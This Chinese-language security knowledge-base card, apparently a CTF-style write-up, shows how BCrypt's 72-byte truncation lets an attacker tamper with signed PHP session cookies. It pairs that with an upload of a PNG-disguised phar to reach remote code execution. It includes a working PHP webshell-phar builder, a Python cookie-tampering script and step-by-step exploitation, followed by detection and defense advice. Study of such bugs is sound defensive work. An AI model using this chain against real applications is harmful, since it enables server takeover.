---
id: crypto-hash-bcrypt-72-signature-truncation-phar-include
title: password_hash 当会话签名：BCrypt 72 字节截断使 JSON 尾部未被认证，篡改 theme 为 phar:// 包含上传 phar 触发 RCE
type: scenario
domain: crypto
path: crypto/hash
technique: bcrypt-72-byte-truncation-signed-session-tamper-phar
tags:
- php
- bcrypt
- password-hash
- truncation
- signature-bypass
- session
- phar
- file-inclusion
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1251
  verified_at: '2026-12-14T13:37:24+08:00'
  notes: 已对照原文与全部27张图片核对：password_hash(secret.json,PASSWORD_BCRYPT) 会话签名、BCrypt 72 字节截断（原文 JSON 长度 90、签名 60 字节）、尾部插入 theme=phar:// 复用原签名、PNG 头 stub phar 经 include 执行均与原文一致；phar 本地 include 实测为原文截图。
url: /docs/crypto/hash/crypto-hash-bcrypt-72-signature-truncation-phar-include/
draft: false
kb_aliases:
- password_hash 签名截断
- BCrypt 72 字节签名绕过
- 会话签名尾部篡改
- phar:// theme 包含
- password_verify 签名碰撞
---

## 一句话结论

应用用 `password_hash($secret . $json, PASSWORD_BCRYPT)` 给会话数据做签名、用 `password_verify` 校验时，BCrypt 只消费前 72 字节：当 `secret + json` 超过 72 字节，第 72 字节之后的 JSON 内容不被签名覆盖，攻击者可追加或修改键（如 `theme`）而签名仍通过；再借 `include($session->get('theme') . '.css')` 用 `phar://` 包含上传的 phar 文件，执行其中的 PHP 代码。

## 原理

- **BCrypt 截断是算法属性**：`PASSWORD_BCRYPT` 的密钥调度最多读取口令的前 72 字节（PHP 手册明确标注「超过 72 字符会被截断」）。`password_hash` 不报错，`password_verify` 也只比较截断后的结果。
- **签名输入结构**：会话类把 `secret . json_encode($data)` 交给 `password_hash`，cookie 为 `base64(json) . '.' . base64(signature)`；校验时 `password_verify($secret . $string, $signature)`。由于 secret 长度固定，签名实际只覆盖 `secret` + JSON 的前 `72 - len(secret)` 字节，JSON 尾部是未认证区。
- **篡改点**：攻击者拿到一个合法 cookie（登录后触发一次 `flash`/`error` 让 JSON 变长，超过 72 字节阈值），在未认证的 JSON 尾部插入 `"theme":"phar://uploads/<avatar>/exp"`，保持前 72 字节逐字节不变；重新 base64 编码 data、签名原样复用，`password_verify` 仍返回 true，`json_decode` 得到的 data 已含攻击者的 theme。
- **落地点**：页面 `include($session->get('theme', 'light') . '.css')`，theme 可控即任意文件包含；`phar://uploads/<avatar>/exp` 加后缀 `.css` 指向 phar 内的 `exp.css`，phar 中该文件内容是 `<?php system($_GET["cmd"]); ?>`，include 时执行。
- **上传通过**：phar 用 PNG 文件头作 stub（`hex2bin('89504e47...') . '<?php __HALT_COMPILER(); ?>'`），文件类型检查识别为 image/png，落盘路径可由响应/会话 avatar 字段获得。
- **为什么危险**：把口令哈希函数当消息认证码用，且算法会静默截断输入——签名与数据不在同一完整表示上，未认证字节可被任意改写；这不是「哈希碰撞」而是「认证覆盖范围缺失」。

## 触发条件

- 应用自己实现会话签名，签名算法是 `password_hash(secret . data, PASSWORD_BCRYPT)` + `password_verify`，而不是 HMAC。
- `secret + data` 超过 72 字节（secret 较长或会话 JSON 较长，可通过登录后触发 flash/错误信息等把数据撑大）。
- 攻击者能拿到至少一个合法签名 cookie。
- 应用存在由会话数据驱动的 `include`/`require` 路径（如 theme、模板名），且允许 `phar://` 流封装。
- 存在可上传文件的功能，文件类型检查可被 PNG 头等伪装通过；phar 文件可被 Web 进程读取。

## 利用步骤

1. 登录并触发一次错误/闪存消息，使会话 JSON 变长（原文示例 JSON 长度约 90 字节，secret 为环境变量）。
2. 解码 cookie：`data = urlsafe_base64_decode(cookie.split('.')[0])`，`signature` 保持不动。
3. 在 JSON 尾部（确保位于 `secret` + 前 72 字节之后）插入 `"theme":"phar://uploads/<avatar>/exp"`，得到合法 JSON。
4. 重新 urlsafe base64 编码 data，与原 signature 拼成新 cookie。
5. 上传 PNG 头伪装的 phar（内含 `exp.css` 一句话），从会话 avatar 字段取得路径。
6. 带新 cookie 访问 `index.php?cmd=<命令>`，`include(phar://.../exp.css)` 执行命令并回显。

## PoC

生成 phar（PNG 头 stub，PNG 头同时骗过图片类型检查）：

```php
<?php
$png_header = hex2bin('89504e470d0a1a0a0000000d49484452000000400000004000');
$phar = new Phar('exp.phar');
$phar->startBuffering();
$phar->addFromString('exp.css', '<?php system($_GET["cmd"]); ?>');
$phar->setStub($png_header . '<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
```

篡改 cookie（保持前 72 字节不变，在尾部插入 theme）：

```python
import base64, json
data_b64, sig = cookie.split('.')
raw = base64.urlsafe_b64decode(data_b64 + '=' * (-len(data_b64) % 4))
payload = raw.replace(b'}}', b'}},"theme":"phar://uploads/' + avatar + b'/exp"}}')
print(base64.urlsafe_b64encode(payload).decode().rstrip('=') + '.' + sig)
```

说明：原文实测本地 `include("phar://exp.phar/exp.css")` 可执行 `system($_GET["cmd"])`；cookie 篡改后的 JSON 需保持合法（按实际数据结构在 72 字节之后插入键）。

## 变体与关联

- 同源截断：[[crypto-hash-bcrypt-72-byte-truncation-auth-bypass]]（BCrypt 72 字节截断用于口令认证绕过；本卡是同一算法属性用于「签名覆盖不全」，sink 与利用链不同）。
- phar 包含：上传 phar + `phar://` 路径进入 include/文件函数；也可触发 phar 元数据反序列化（视 PHP 版本与调用）。
- 变体：若 secret 前缀很长，未认证的 JSON 区间变小，但仍可在其中插入短键；若签名算法换成 `md5(secret.data)` 则可用长度扩展/碰撞类思路，性质不同。
- 关联：[[web-php-deserialization-fileowner-phar-trigger-photogallery]]、[[web-php-deserialization-zlib-temp-file-windows-trailing-dot-phar]]（phar 触发方式）。
- 边界：签名改用 `hash_hmac('sha256', ...)` 且比较使用 `hash_equals` 时失效；`phar://` 被禁用、include 路径白名单化、上传目录不可被 include 时链断。

## 检测与防御

- 防御：会话完整性用 HMAC（`hash_hmac('sha256', $data, $key)` + `hash_equals`），不要用 `password_hash`/`password_verify` 当 MAC；对签名输入显式限制长度并校验 JSON schema；include 的模板/主题名用白名单映射，不拼接用户可控路径；禁用不必要的 `phar://` 流。
- 检测：cookie 中 data 段 base64 解码后出现 `phar://`、`uploads/`、`theme` 等注入键；签名长度固定但 data 长度异常增长；上传图片中夹带 `__HALT_COMPILER`、`<?php` 特征；include 打开 phar 封装的日志。
- 加固：上传文件强制重编码并剥离尾部附加数据；上传目录移出可 include 范围并禁止执行；PHP 升级后仍应把 phar 视为可执行容器。
